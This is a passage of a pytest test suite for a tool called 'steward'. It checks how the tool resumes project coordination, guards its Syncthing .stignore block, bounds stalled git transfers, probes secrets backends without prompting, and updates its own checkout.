        held, heading = first.replace(b"/project/local\n", b""), OTHERS.encode()
        path.write_bytes(b"/mine\n" + held + b"\n/last\n")
        resume(capsys)
        added = held.replace(heading, b"/project/local\n" + heading)
        assert path.read_bytes() == b"/mine\n" + added + b"\n/last\n"
        return
    if (
        state == "whole"
    ):  # the root was a checkout, which init excluded whole: only a person's init drops that
        path.write_bytes(begin + OTHERS.encode() + b"\n/project\n" + end)
        assert resume(capsys, code=1).err == (
            f"steward resume: {path} line 3 excludes {lab.projects}/project from the sync, so it stays on "
            f"this machine; run `steward init` at the root{AGAIN}. The line: /project\n"
        )
        return
    if state == "shut":  # a folder steward cannot list, in a checkout made since, stops no project's lines
        if os.geteuid() == 0:
            pytest.skip("root lists every directory")
        path.write_bytes(begin + end)
        (lab.projects / "new" / ".git").mkdir(parents=True)
        (lab.projects / "new" / "data").mkdir(mode=0)
        said = resume(capsys).out
        assert (
            f"left out of steward's block of .stignore: steward cannot look at {lab.projects}/new/data"
            in said
        )
        assert b"\n/project/local\n" in path.read_bytes()
        return
    pair = begin + b"/old\n" + end
    if state == "below":  # the owner's lines below the block are Syncthing's after it: none is checked
        (lab.projects / "odd[1]").mkdir()
        (lab.projects / "odd[1]" / "project.toml").write_text("")
        path.write_bytes(pair + b"#include more.stignore\n!/project/**\n")
        resume(capsys)
        assert b"\n/odd\\[1\\]/local\n" in path.read_bytes()
        return
    if state == "escaped":  # the block would go below the line, which Syncthing needs before every pattern
        written = b"#escape=|\n" + owners
        path.write_bytes(written)
        assert resume(capsys, code=1).err == (
            f"steward resume: {path} line 1, above steward's block, may let {lab.projects}/project/.git back "
            "into the sync, as Syncthing reads each line, steward's block too, with the escape character it "
            "sets, and refuses the whole file where it stands below a pattern; take that line out and escape "
            f"with a backslash{AGAIN}. The line: #escape=|\n"
        )
        assert path.read_bytes() == written
        return
    if state == "included":  # an owner's include above the block, which Syncthing's first match lets decide
        written = b"// mine\n(?i)!/PROJECT/local\n" + pair
        path.write_bytes(written)
        said = resume(capsys, code=1).err
        assert said == (
            f"steward resume: {path} line 2, above steward's block, may let {lab.projects}/project/local "
            "back into the sync, as Syncthing's first matching line decides; move that line below the block"
            f"{AGAIN}. The line: (?i)!/PROJECT/local\n"
        )
        assert path.read_bytes() == written and not (taker / "local" / "installed").exists()
        path.write_bytes(pair + b"(?i)!/PROJECT/local\n")  # below it: the block's exclusion comes first
        resume(capsys)
        return
    if state in ("nested", "suffix", "checkout"):  # what only a whole-tree line or section 3 excludes
        (lab.projects / "keep" / "repo" / ".git").mkdir(parents=True)
        lines = {
            "nested": ["!/project/src/legacy/**"],
            # a name of the class above it, the suffix's own too, proves no class: each other such file is
            # the `!` line's
            "suffix": [
                ".git",
                *TREE,
                "x.db-wal",
                "*x.db-wal",
                ".db-wal",
                "*.db-shm",
                "!/project/other.db-wal",
            ],
            "checkout": ["!/keep/repo/**"],
        }[state]
        written = "".join(f"{line}\n" for line in lines).encode() + pair
        path.write_bytes(written)
        what = {
            "nested": f"each .git under {lab.projects}",
            "suffix": f"each *.db-wal file under {lab.projects}",
            "checkout": f"{lab.projects}/keep/repo",
        }[state]
        assert resume(capsys, code=1).err == (
            f"steward resume: {path} line {len(lines)}, above steward's block, may let {what} back into the "
            f"sync, as Syncthing's first matching line decides; move that line below the block{AGAIN}. The "
            f"line: {lines[-1]}\n"
        )
        assert path.read_bytes() == written and not (taker / "local" / "installed").exists()
        return
    if state == "spaced":  # a checkout whose name ends in a space, which Syncthing drops from every line
        (lab.projects / "repo " / ".git").mkdir(parents=True)
        assert resume(capsys, code=1).err == (
            f"steward resume: no line of {path} can exclude {lab.projects}/repo , as Syncthing reads each "
            f"line without the spaces at its ends; rename it so no space ends its name{AGAIN}\n"
        )
        assert not path.exists()
        return
    written = {
        "broken": begin + owners,
        "twice": pair + owners + b"\n" + pair,
        "reversed": end + owners + b"\n" + begin,
    }[state]
    path.write_bytes(written)
    said = resume(capsys, code=1).err
    counts = {"broken": "1 begin and 0", "twice": "2 begin and 2", "reversed": "1 begin and 1"}[state]
    assert said == (
        f"steward resume: {path} holds {counts} end lines of steward's block, where it keeps one of each, in "
        "that order; repair those lines alone and keep every other: remove a stray one, or put back a "
        f"missing one, `{BEGIN.decode()}` before the block's first line, `{END.decode()}` after its last"
        f"{AGAIN}\n"
    )
    assert path.read_bytes() == written


@pytest.mark.parametrize("state", ["staging", "src", "local", "stignore", "left"])
def test_a_resume_writes_nothing_over_or_through_what_it_did_not_make_and_names_the_fix(
    lab, taker, capsys, state
):
    # What a link at `src` or steward's own `local` leads to is in ~/Projects, where Syncthing would carry it
    src, kept = taker / "src", (lab.projects if state in ("src", "local") else lab.tmp) / "kept"
    at = {"staging": src / ".app.clone", "src": src, "local": lab.projects / "steward" / "local"}.get(state)
    if state in ("src", "local") and at.exists():
        at.rename(kept)
    kept.mkdir(exist_ok=True)
    (kept / "x").write_text("x\n")
    if state == "left":  # a clone cut off left a directory it cannot delete from
        locked = src / ".app.clone" / "objects"
        locked.mkdir(parents=True)
        (locked / "pack").write_text("")
        locked.chmod(0o555)
        try:
            said = resume(capsys, code=1).err
        finally:
            locked.chmod(0o755)
        staging = src / ".app.clone"
        assert said == (
            f"steward resume: {staging} holds what a clone cut off left, which steward could not delete "
            f"(Permission denied); make {staging}{dispatch.RESTORE}, or move it away{AGAIN}. The first entry "
            f"left: {locked / 'pack'}\n"
        )
        resume(capsys)  # its bits back: deleted, then cloned
        assert (src / "app" / ".git").is_dir() and not staging.exists()
        return
    if state == "stignore":
        at = lab.projects / ".stignore"
        at.mkdir()
    else:  # at a clone's dot-name, as Syncthing may carry a link there, or at what the block excludes
        at.symlink_to(kept)
    said = {
        "staging": f"{at} is a link, which steward never makes there, so it neither deletes it nor clones "
        "there; move it away",
        "src": linked(at),
        "local": linked(at),
        "stignore": f"{at} is a directory, not a file, so steward writes nothing over it; move it away",
    }[state]
    assert resume(capsys, code=1).err == f"steward resume: {said}{AGAIN}\n"
    assert os.listdir(kept) == ["x"]  # nothing cloned or written through it
    if state in ("src", "local"):  # the link replaced by what it leads to: a run again goes on
        at.unlink()
        kept = kept.rename(at)
    else:  # moved away
        (at.rmdir if state == "stignore" else at.unlink)()
    resume(capsys)
    assert (kept / "x").read_text() == "x\n" and (src / "app" / ".git").is_dir()


@pytest.mark.parametrize("state", ["checkout", "project"])
def test_a_resume_refuses_a_checkout_or_a_project_it_cannot_look_at(lab, taker, capsys, state):
    unsearched = taker / "src" if state == "checkout" else lab.projects / "other"
    unsearched.mkdir(exist_ok=True)
    looked = unsearched / ("app" if state == "checkout" else "project.toml")
    if state == "project":
        looked.write_text("")
    unsearched.chmod(0o600)  # listed, never searched: what is in it cannot be looked at
    try:
        said = resume(capsys, code=1).err
    finally:
        unsearched.chmod(0o755)
    assert said == (
        f"steward resume: steward cannot look at {looked} (Permission denied), so it cannot tell what is "
        f"there; make it readable by you{AGAIN}\n"
    )
    # Before the clone, or before .stignore is written
    assert not (taker / "src" / "app" if state == "checkout" else lab.projects / ".stignore").exists()


def test_a_look_no_bit_of_the_owners_clears_refuses_with_no_step_of_theirs(tmp_path):
    # Resume's probe of a checkout through a `src` that is a file fails with ENOTDIR, which no bit of the
    # owner's clears, so the refusal keeps the system's words and asks for no bits (#440)
    (tmp_path / "src").write_text("")
    looked = tmp_path / "src" / "app"
    with pytest.raises(dispatch.Refused) as refused:
        dispatch.probe(stat.S_ISDIR, looked)
    assert str(refused.value) == (
        f"steward cannot look at {looked} (Not a directory), so it cannot tell what is there; clear that"
    )


@pytest.mark.parametrize("limit", [None, "1000"])
def test_a_resume_runs_each_git_that_progresses_to_its_end_however_little_git_says(
    lab, taker, capsys, monkeypatch, limit
):
    # Every pack origin sends comes at about 600 KB/s (`uploadpack.packObjectsHook`), which upload-pack passes
    # on in bursts of about 45 KB, one each 0.075 s, so each transfer below takes about 6 s, three bounds,
    # with git silent through the fetches but for the remote's first lines (`STALL`); and with the owner's
    # `fetch.unpackLimit` past each pack's count, which would send it to unpack-objects
    submodule(lab)
    if limit:
        git("config", "--global", "fetch.unpackLimit", limit, cwd=lab.tmp)
    big = [(f"big{n}", os.urandom(3_600_000)) for n in range(2)]
    (lab.seed / "big").write_bytes(big[0][1])
    git("add", "big", cwd=lab.seed)
    git("commit", "--quiet", "-m", "big", cwd=lab.seed)
    git("push", "--quiet", "origin", "HEAD:main", cwd=lab.seed)
    throttle = lab.tmp / "throttle.py"
    throttle.write_text(
        "import os, time\nwhile chunk := os.read(0, 4096):\n    os.write(1, chunk)\n    time.sleep(0.0068)\n"
    )
    hook = write_script(lab.tmp / "throttled", f'"$@" | {sys.executable} {throttle}')
    git("config", "--global", "uploadpack.packObjectsHook", str(hook), cwd=lab.tmp)
    monkeypatch.setattr(dispatch, "GIT_STALL", STALL)
    app = taker / "src" / "app"
    resume(capsys)  # the app's clone
    (lab.seed / "big").write_bytes(big[1][1])
    git("commit", "--quiet", "-am", "bigger", cwd=lab.seed)
    git("push", "--quiet", "origin", "HEAD:main", cwd=lab.seed)
    moved(lab, big[0])
    resume(capsys)  # the app's fetch
    git("merge", "--quiet", "--ff-only", "origin/main", cwd=app)
    resume(capsys)  # the submodule's
    assert (app / "big").read_bytes() == big[1][1]
    assert git("rev-parse", "HEAD", cwd=app / "sub") == git("rev-parse", "main", cwd=lab.tmp / "sub.git")


@pytest.mark.parametrize("state", ["clone", "fetch", "tool", "submodule"])
def test_a_resume_bounds_each_git_that_moves_a_whole_repository_by_its_progress(
    lab, taker, capsys, monkeypatch, fake_bin, state
):
    # A git whose git directory does not grow for a bound stalls, after it grew once in the first too
    # (`STALL`): its fake outlives two
    monkeypatch.setattr(dispatch, "GIT_STALL", STALL)
    if state == "submodule":  # one to update, as resume updates none where there is none
        submodule(lab)
    if state == "tool":  # a commit to fetch, as resume fetches none while the tool is at origin's
        pushed(lab, {"more": "theirs\n"})
    on = {
        "clone": '*" clone "*kulmin/app*',
        "fetch": '*" fetch "*kulmin/app*',
        "tool": '*" fetch "*kulmin/steward*',
        "submodule": '*" submodule update "*',
    }[state]
    grown = (
        'for at; do :; done; [ "$at" = "${at%.clone}" ] && at=$PWD; mkdir -p "$at/.git/objects"; sleep 0.2; '
        f'head -c 4096 /dev/zero > "$at/.git/objects/once"; exec sleep {4 * STALL}'
    )
    write_script(fake_bin / "git", f'case " $* " in {on}) {grown} ;; esac\nexec {shutil.which("git")} "$@"')
    said = resume(capsys, code=1).err
    cwd = {"clone": taker / "src", "tool": lab.tool}.get(state, taker / "src" / "app")
    grows = {"clone": taker / "src" / ".app.clone", "tool": lab.tool / ".git"}.get(state, cwd / ".git")
    held = HELD if state in ("fetch", "submodule") else ""
    assert f" in {cwd} made no progress in {STALL} s: {grows} did not change{held}{AGAIN}" in said
    assert {"tool": "kulmin/steward", "submodule": "git submodule update"}.get(state, "kulmin/app") in said


def test_a_resume_counts_any_change_of_a_git_directory_as_progress(lab, taker, capsys, monkeypatch, fake_bin):
    # In fifths of a bound (`STALL`): before git's own fetch, one file of a size that stays is written anew
    # each fifth for 24, and 2 MB come at 2, which the owner's gc deletes at 8: the directory grows, shrinks,
    # then only its mtime moves; then for 13 each only a rename moves a directory's mtime, as git's rename of
    # a whole pack does: in the git directory itself, then in one in it
    monkeypatch.setattr(dispatch, "GIT_STALL", STALL)
    changes = (
        'g="$PWD/.git"; o="$g/objects"; n=0; while [ $n -lt 52 ]; do '
        '[ $n = 2 ] && head -c 2000000 /dev/zero > "$o/old"; [ $n = 8 ] && rm "$o/old"; '
        'if [ $n -lt 24 ]; then head -c 4096 /dev/zero > "$o/same"; '
        'elif [ $n = 24 ]; then mv "$o/same" "$g/same"; '
        'elif [ $n -lt 38 ]; then mv "$g/same" "$g/moved"; mv "$g/moved" "$g/same"; '
        'elif [ $n = 38 ]; then mv "$g/same" "$o/same"; '
        f'else mv "$o/same" "$o/moved"; mv "$o/moved" "$o/same"; fi; sleep {STALL / 5}; n=$((n + 1)); done'
    )
    on = '*" fetch "*kulmin/app*'
    write_script(fake_bin / "git", f'case " $* " in {on}) {changes} ;; esac\nexec {shutil.which("git")} "$@"')
    resume(capsys)
    main = git("rev-parse", "main", cwd=lab.origin)
    assert git("rev-parse", "refs/remotes/origin/main", cwd=taker / "src" / "app") == main


@pytest.mark.parametrize(
    "state",
    ["novault", "nokey", "unreached", "noagent", "planted", "planted, macOS faked", "answers", "unanswered"],
)
def test_a_resume_checks_the_secrets_backend_and_never_prompts(lab, taker, capsys, monkeypatch, state):
    toml(lab, 'agent_prefix = ""', 'agent_prefix = "agents/project/"')
    key, sockets = taker / "local" / "keys" / "agents.keyx", taker / "local" / "secret"
    if state != "novault":  # a fake, as its key file is
        (taker / "vault").mkdir(exist_ok=True)
        (taker / "vault" / "agents.kdbx").write_bytes(b"kdbx")
    if state not in ("novault", "nokey"):
        key.parent.mkdir(parents=True)
        key.write_bytes(b"key")
    if state == "unreached":  # listed, never searched: steward cannot tell whether an agent is there
        sockets.mkdir(mode=0o600)
    if state == "planted, macOS faked":  # which tells such a file from a socket nothing listens on
        state = "planted"
        monkeypatch.setattr(socket, "socket", MacSocket)
    if state == "planted":  # a file at the socket's name, where the OS keyring would start the agent
        sockets.mkdir(mode=0o700)
        (sockets / "agent.sock").write_text("")
        system = lab.tmp / "system"
        system.mkdir()
        write_script(system / "gdbus", "echo \"([objectpath '/item'], @ao [])\"")
        write_script(system / "security", "")  # macOS's keyring, which holds the password too
        for tool in ("secret-tool", "keepassxc-cli"):
            write_script(system / tool, "exit 1")
        confstr = os.confstr
        monkeypatch.setattr(os, "confstr", lambda name: str(system) if name == "CS_PATH" else confstr(name))
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(lab.tmp))
    if state in ("answers", "unanswered"):  # secret-tool where project.toml names it, never the real one
        said = "echo 'Cannot autolaunch D-Bus' >&2; " if state == "unanswered" else ""
        tool = write_script(lab.tmp / "secret-tool", f'{said}echo "$@" >> "{lab.tmp}/looked"; exit 1')
        toml(lab, 'backend = "keepassxc"', f'backend = "secret-service"\nsecret_tool = "{tool}"')
    try:
        said = resume(capsys, code=1 if state == "nokey" else 0)
    finally:
        if state == "unreached":
            sockets.chmod(0o700)
    if state == "nokey":
        assert said.err == (
            f"steward resume: the vault's key file {key} is not here, as it never syncs; copy it from a "
            f"machine that has it, out of band, mode 600{HELD}{AGAIN}\n"
        )
        return
    if state == "novault":  # no machine has its key file (#584): each later step is made, to the end
        assert f"WARN: secrets: {secret.UNMADE}\n" in said.out and "key file" not in said.out + said.err
        assert "run: started a coordinator run here (plain)\n" in said.out and logged(taker, "run.started")
        assert said.out.endswith("resumed: this machine coordinates the project now\n")
        return
    if state == "unreached":  # by its cause and fix, never read as no agent
        assert (
            f"WARN: secrets: the agent does not answer for agents/project/: refused: steward cannot reach "
            f"{sockets}, the agent's folder; make {sockets.parent}{dispatch.RESTORE}; the owner unlocks the "
            f"vault with `steward secret unlock` at their own terminal. The system said: [Errno 13] "
            f"Permission denied: '{sockets}'\n"
        ) in said.out
        return
    assert {
        "noagent": f"WARN: secrets: no agent holds the vault unlocked, so no lane reads a secret: {LOCKED}\n",
        "planted": "WARN: secrets: the agent does not answer for agents/project/: "
        f"{sockets / 'agent.sock'} is a link, a FIFO or another file steward did not make: remove it, and "
        "steward makes it anew; the owner unlocks the vault with `steward secret unlock` at their own "
        "terminal\n",
        "answers": f"secrets: secret-service: the desktop keyring answers, through {lab.tmp}/secret-tool\n",
        "unanswered": "WARN: secrets: the desktop keyring gave secret-tool no answer. It said: Cannot "
        "autolaunch "
        "D-Bus\n",
    }[state] in said.out
    if state not in ("noagent", "planted"):  # a lookup that matches no entry: no value is read
        assert (lab.tmp / "looked").read_text() == "lookup steward-resume probe\n"


def test_a_resume_starts_a_run_under_orca_only_in_the_coordinators_terminal(lab, taker, capsys):
    toml(lab, 'backend = "auto"', 'backend = "orca"')
    said = resume(capsys, code=1).err
    assert said == (
        "steward resume: the orca backend is chosen, but this is no Orca terminal of the root's coordinator "
        f"(ORCA_WORKTREE_ID is not set); run `steward resume` in one at {taker}{HELD}{AGAIN}\n"
    )
    assert not logged(taker, "run.started")


def test_a_resume_starts_a_run_anew_once_its_own_has_ended(lab, taker, capsys):
    toml(lab, 'setup = ""', 'setup = ""\nrole = "reference"')  # no lease: the run is this host's at epoch 1
    resume(capsys)
    events.append(
        taker, "run.ended", actor="root", data={"run": None}, environ=dict(os.environ)
    )  # its handoff
    assert "run: started a coordinator run here (plain)\n" in resume(capsys).out
    assert [event["kind"] for event in logged(taker) if event["kind"].startswith("run.")][-3:] == [
        "run.started",
        "run.ended",
        "run.started",
    ]
    assert "coordinator run goes on" in resume(capsys).out


def test_a_resume_on_macos_asks_syncthing_where_it_keeps_its_config_there_and_folds_names(
    lab, taker, syncthing, capsys, monkeypatch, isolated_env
):
    mac, linux = isolated_env / SYNCTHING["darwin"], isolated_env / SYNCTHING["linux"]
    for folder in (mac, linux):
        folder.mkdir(parents=True, exist_ok=True)
    shutil.move(syncthing.config, mac / "config.xml")
    # Syncthing's matcher folds case on macOS, so these are the clone's and `local/`'s, which never sync
    syncthing.need = ["project/SRC/App/x", "project/Local/y"]
    monkeypatch.setattr(sys, "platform", "darwin")
    out = resume(capsys).out
    assert "sync: no conflict copy, and Syncthing has brought each file this machine needs\n" in out
    link = claude_memory(taker, os.environ)
    assert link.is_relative_to(isolated_env) and link.resolve() == (taker / "memory").resolve()
    monkeypatch.setattr(sys, "platform", "linux")  # where the same names are other files, which it needs
    shutil.move(mac / "config.xml", linux / "config.xml")
    assert f"Syncthing has not brought {taker}/SRC/App/x here yet" in resume(capsys, code=1).err


# `steward watch tool` (#585): step 1 again and again while a root coordinates, on the lab's tool checkout.


def pushed(lab, edits, message="a merge"):
    """Merge into the tool's origin: each file of `edits`, by its path, with its text; its commit."""
    for name, text in edits.items():
        (lab.tool_seed / name).write_text(text)
    git("add", "--all", cwd=lab.tool_seed)
    git("commit", "--quiet", "-m", message, cwd=lab.tool_seed)
    git("push", "--quiet", "origin", "HEAD:main", cwd=lab.tool_seed)
    return git("rev-parse", "HEAD", cwd=lab.tool_seed)


@pytest.fixture
def launcher(lab):
    """The launcher of the tool's checkout, once that holds this steward's code, its `install` the lab's."""
    skipped = shutil.ignore_patterns("__pycache__")
    for name in ("bin", "catalog", "skills", "steward"):
        shutil.copytree(CHECKOUT / name, lab.tool_seed / name, ignore=skipped, dirs_exist_ok=True)
    (lab.tool_seed / ".gitignore").write_text("__pycache__/\n")
    pushed(lab, {})
    git("pull", "--quiet", "--ff-only", cwd=lab.tool)
    return lab.tool / "bin" / "steward"


def tool_kinds(lab):
    """The kind of each event `watch tool` logged."""
    return [event["kind"] for event in logged(lab.root) if event["actor"] == "monitor:tool"]


def renewing(lab):
    """The tool's `renewal.py`, where a watcher or the relay that goes on with it says NEW."""
    code = (lab.tool_seed / "steward" / "renewal.py").read_text()
    taken = "        if self.handed is not None:\n"
    assert code.count(taken) == 1
    return code.replace(taken, f'{taken}            print("NEW", flush=True)\n')


def test_the_tool_s_watcher_brings_a_merge_here_and_every_watcher_goes_on_with_the_new_code_unseen(
    lab, launcher, watching
):
    # The lab's project is not steward's own. Its one check runs once a day, and is in flight all along
    runs, go = lab.tmp / "runs", lab.tmp / "go"
    script = f'echo start >> "{runs}"\nwhile [ ! -e "{go}" ]; do sleep 0.05; done\necho end >> "{runs}"'
    write_script(lab.root / "c.sh", f"{script}\necho down\nexit 1")
    with (lab.root / "project.toml").open("a") as toml:
        toml.write('\n[[checks]]\nname = "c"\ngroup = "g"\ncommand = ["./c.sh"]\ninterval = 86400\n')
    resume_module._tool(lab.root)
    (old,) = installs(lab)
    for name in (".#pr.py", "gone.py"):  # an editor's lock, and a module no one can read: both are absent
        (lab.tool / "steward" / name).symlink_to("nowhere")
    tool, lanes_, checks = started = [
        watching(name, lab.root, launcher=(launcher,)) for name in ("tool", "lanes", "checks g")
    ]
    for watcher in started:
        assert watcher.line().startswith("START ")
    events.append(lab.root, "root.started", actor="root", data={}, environ=os.environ)  # a relay starts there
    relay = watching("relay", lab.root, launcher=(launcher,))
    soon(lambda: watch.relaying(lab.root) and runs.exists(), "the relay and the check's run")
    monitor = cache.monitors_dir(lab.root) / "lanes.json"
    since = json.loads(monitor.read_text())["started_at"]

    # Code that does not start: a hand's, half edited, in the checkout, and a merge's, which never gets there
    edited = lab.tool / "steward" / "pr.py"
    whole = edited.read_text()
    edited.write_text("def")
    line = tool.line()
    assert line.startswith("TOOL steward the steward in ") and "; undo or correct " in line == relay.line()
    os.utime(edited)  # saved again, no better: said once more
    assert tool.line() == relay.line() == line
    edited.write_text(whole)
    soon(lambda: tool_kinds(lab)[-1] == "tool.updated", "the edit undone")
    pushed(lab, {"steward/pr.py": "raise ImportError('broken')\n"})
    line = tool.line()
    assert line.startswith("TOOL steward the steward at the tip of ") and "ImportError: broken" in line
    assert "; merge a fix there" in line == relay.line() and git("rev-parse", "HEAD", cwd=lab.tool) == old

    # The fix: each goes on as the same watcher, whose lock is never free, and the relay after its last line.
    # A Claude root is on record, whose other watchers `steward handoff` stopped: going over starts none
    root = {"pid": os.getpid(), "started": process.start_time(os.getpid()), "agent": "claude"}
    (monitor.parent / arming.ROOT).write_text(json.dumps(root))
    assert arming.claude_root(lab.root)
    (monitor.parent / relay_module.RELAY).unlink()  # as a read of it that fails
    head = pushed(lab, {"steward/pr.py": whole, "steward/renewal.py": renewing(lab)})
    while not select.select([lanes_.process.stdout], [], [], 0)[0]:
        assert watch.running(lab.root, "lanes")
    for watcher in (lanes_, tool, relay):
        assert watcher.line() == "NEW"
    assert git("rev-parse", "HEAD", cwd=lab.tool) == head
    soon(lambda: installs(lab) == [old, head], "the install")
    assert json.loads(monitor.read_text())["started_at"] == since
    checks.quiet()  # it waits for its run, whose outcome it would lose
    valid = (lab.root / "project.toml").read_text()
    (lab.root / "project.toml").write_text(f"{valid}\n[[checks")  # which stops no watcher that runs
    go.touch()
    assert [checks.line(), checks.line()] == ["ALERT c down", "NEW"]
    assert relay.line() == "ALERT c down"
    checks.quiet()
    (lab.root / "project.toml").write_text(valid)
    checks.quiet()
    assert checks.process.poll() is None
    assert runs.read_text().split() == ["start", "end"]  # and knows that the next is due in a day
    assert len(logged(lab.root, "monitor.started")) == 3 and not logged(lab.root, "monitor.stopped")
    assert tool_kinds(lab) == ["monitor.started", "tool.stuck", *["tool.stuck", "tool.updated"] * 2]


@pytest.mark.parametrize("state", ["detached", "diverged", "dirty", "install", "mode", "revert", "untracked"])
def test_a_tool_that_cannot_follow_its_branch_is_left_as_it_is_and_said_once_per_state(lab, capfd, state):
    def tick():
        resume_module._tick(lab.root, dict(os.environ))

    def said():
        return [event["data"]["text"] for event in logged(lab.root, "tool.stuck")]

    tick()
    ours = f'# ours\ngit rev-parse HEAD >> "{lab.installs}"'
    if state == "detached":
        git("checkout", "--quiet", "--detach", cwd=lab.tool)
    elif state == "diverged":
        git("commit", "--quiet", "--allow-empty", "-m", "mine", cwd=lab.tool)
    elif state == "dirty":
        write_script(lab.tool / "install", ours)
        (lab.tool / "more").write_text("mine\n")
    elif state == "untracked":  # a file where the merge needs a directory
        (lab.tool / "thing").write_text("mine\n")
        (lab.tool_seed / "thing").mkdir()
        (lab.tool_seed / "thing" / "a").write_text("theirs\n")
    kept = git("rev-parse", "HEAD", cwd=lab.tool), git("status", "--porcelain", cwd=lab.tool)
    write_script(lab.tool_seed / "install", "exit 3" if state == "install" else "exit 0")
    if state == "mode":
        (lab.tool_seed / "install").chmod(0o644)
    elif state == "revert":  # to a steward of before the hand-over
        (lab.tool_seed / "bin" / "steward").write_text("")
    pushed(lab, {})
    tick()
    tick()
    arrives = state in ("install", "mode")  # each merge, so HEAD moves with it
    tried = state == "revert"  # each merge too, which fails as a commit of its own
    pushed(lab, {"more": "theirs\n"})  # one more file in the way: git's words change, the cause does not
    tick()
    tick()
    texts = said()
    assert len(texts) == 1 + (arrives or tried)
    fix = {
        "detached": "is on no branch, so steward cannot tell what to pull; finish or abort a rebase",
        "diverged": "then rebase onto origin's (`git pull --rebase`)",
        "dirty": "; commit your change, if there is one, then rebase onto origin's",
        "install": f"the tool's `install` exited 3; run {lab.tool / 'install'} and correct what it says",
        "mode": f"{lab.tool / 'install'} cannot run; check that it is there",
        "revert": "It said: it takes no hand-over from a running watcher",
    }
    fix["untracked"] = fix["dirty"]
    assert all(fix[state] in text for text in texts)
    if not arrives:
        assert (git("rev-parse", "HEAD", cwd=lab.tool), git("status", "--porcelain", cwd=lab.tool)) == kept
        # A step taken that leaves it stuck is said once more, and no further merge is
        if state == "detached":
            git("switch", "--quiet", "--create", "mine", cwd=lab.tool)
        elif tried:  # a fix that does not start either; what it says is long, and differs by trial
            pushed(lab, {"bin/steward": "raise SystemExit(__file__ + 'x' * 4000)"})
        else:
            git("add", "--all", cwd=lab.tool)
            git("commit", "--quiet", "--allow-empty", "-m", "my change", cwd=lab.tool)
        tick()
        if not tried:
            pushed(lab, {"more": "theirs again\n"})
        tick()
        (text,) = said()[len(texts) :]
        assert {"detached": "; switch back to the branch", "revert": "; merge a fix there"}.get(
            state, fix[state]
        ) in text
    # Followed again, then stuck again: a new cause, though its words are the old one's
    before = len(said())
    if state == "detached":  # by the step it names
        git("switch", "--quiet", "main", cwd=lab.tool)
    else:
        git("checkout", "--quiet", "--force", "-B", "main", "origin/main", cwd=lab.tool)
    write_script(lab.tool_seed / "install", ours)
    head = pushed(lab, {"bin/steward": f"print({renewal_module.RENEWED!r})"})
    tick()
    assert git("rev-parse", "HEAD", cwd=lab.tool) == head == installs(lab)[-1]
    git("checkout", "--quiet", "--detach", cwd=lab.tool)
    tick()
    assert len(said()) == before + 1
    # Origin's tip does not start, and the checkout holds it, with the owner's fix on top: nothing to merge
    git("switch", "--quiet", "main", cwd=lab.tool)
    pushed(lab, {"bin/steward": "raise SystemExit(1)"})
    git("pull", "--quiet", "--ff-only", cwd=lab.tool)
    git("commit", "--quiet", "--allow-empty", "-m", "a fix", cwd=lab.tool)
    tick()
    assert len(said()) == before + 1 and installs(lab)[-1] == git("rev-parse", "HEAD", cwd=lab.tool) != head
    assert capfd.readouterr().out == ""  # the watcher's stdout holds only its lines


def test_a_merge_whose_write_fails_leaves_each_file_as_it_was_and_arrives_once_writes_work(lab, monkeypatch):
    def tick():
        resume_module._tick(lab.root, dict(os.environ))
        return [event["data"]["text"] for event in logged(lab.root, "tool.stuck")]

    def held():
        files = [path for path in lab.tool.rglob("*") if ".git" not in path.parts and path.is_file()]
        return {path: path.read_text() for path in files}, git("status", "--porcelain", cwd=lab.tool)

    for name in ("gone", "real", "shut"):
        (lab.tool_seed / name).mkdir()
    links = [lab.tool_seed / name for name in ("link", "shut/link")]  # the merge makes each a directory
    for link in links:
        link.symlink_to(lab.tool / "real")
    ready = f"print({renewal_module.RENEWED!r})"
    olds = {name: "old\n" for name in ("gone/a", "more", "real/a", "shut/a", "thing")}
    old = pushed(lab, {"bin/steward": ready, **olds})
    assert tick() == [] and git("rev-parse", "HEAD", cwd=lab.tool) == old
    (lab.tool / "mine").write_text("a hand's\n")
    left = lab.tool / ".git" / "steward-old"  # by an update that was killed
    left.mkdir()
    (left / "0").write_text("older\n")
    before = held()
    shutil.rmtree(lab.tool_seed / "gone")
    (lab.tool_seed / "fresh").mkdir()
    (lab.tool_seed / "thing").unlink()
    (lab.tool_seed / "thing" / "in").mkdir(parents=True)
    for link in links:
        link.unlink()
        link.mkdir()
    news = ("fresh/a", "link/a", "more", "shut/a", "shut/link/a", "thing/in/a")
    head = pushed(lab, {name: "new\n" for name in news})
    (lab.tool / "shut").chmod(0o555)  # git deletes, adds and replaces the others, then fails here
    replace = os.replace

    # macOS refuses a rename in a directory it may not write, where Linux takes one between two links of one
    # file as done (#614)
    def macos(source, target, **at):
        if not at and not os.access(Path(target).parent, os.W_OK):
            raise PermissionError(errno.EACCES, os.strerror(errno.EACCES), source, None, target)
        replace(source, target, **at)

    monkeypatch.setattr(os, "replace", macos)
    try:
        (text,) = tick()
        assert ". A write that failed: clear what" in text and "shut/a" in text.partition("Git said")[2]
        assert "Not put back" not in text
        assert held() == before and git("rev-parse", "HEAD", cwd=lab.tool) == old
        assert not (lab.tool / "fresh").exists() and not left.exists()
        run = dispatch.source_git

        def narrow(*args, **kwargs):  # git makes `thing`, then can make nothing in it
            mask = os.umask(0o222 if "merge" in args else 0o022)
            try:
                return run(*args, **kwargs)
            finally:
                os.umask(mask)

        with monkeypatch.context() as masked:
            masked.setattr(dispatch, "source_git", narrow)
            assert len(tick()) == 1
        assert held() == before and not (lab.tool / "fresh").exists()

        def full(source, target, **at):
            if Path(target) == lab.tool / "gone" / "a":
                raise OSError(errno.ENOSPC, "no space")
            macos(source, target, **at)

        with monkeypatch.context() as disk:  # not even for a directory's entry: what is left is said
            disk.setattr(os, "replace", full)
            assert f"Not put back: {lab.tool / 'gone' / 'a'}. Git said: " in tick()[-1]
        git("restore", "gone/a", cwd=lab.tool)  # by the step it names
        assert held() == before
    finally:
        (lab.tool / "shut").chmod(0o755)
    tick()
    assert tool_kinds(lab)[-1] == "tool.updated" and git("rev-parse", "HEAD", cwd=lab.tool) == head
    assert (lab.tool / "more").read_text() == "new\n" and held()[1] == before[1]


def test_what_fails_for_now_is_said_once_it_has_lasted_and_no_cause_twice_around_it(lab, monkeypatch):
    def tick(lasting=3600):
        monkeypatch.setattr(resume_module, "LASTING", lasting)
        resume_module._tick(lab.root, dict(os.environ))
        return tool_kinds(lab)

    pushed(lab, {"bin/steward": "import os\nos.kill(os.getpid(), 9)"})  # a trial cut short: no verdict
    assert tick() == []
    git("commit", "--quiet", "--allow-empty", "-m", "mine", cwd=lab.tool)
